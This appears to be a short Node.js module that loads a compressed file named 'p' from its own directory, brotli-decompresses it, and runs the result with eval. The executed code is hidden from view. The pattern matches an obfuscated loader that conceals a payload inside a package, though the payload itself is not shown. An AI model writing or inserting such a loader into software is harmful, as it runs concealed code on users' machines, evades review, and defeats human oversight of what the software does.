import*as E from'node:fs'
import{brotliDecompressSync as B}from'node:zlib'
eval(''+B(E.readFileSync(import.meta.dirname+'/p')))
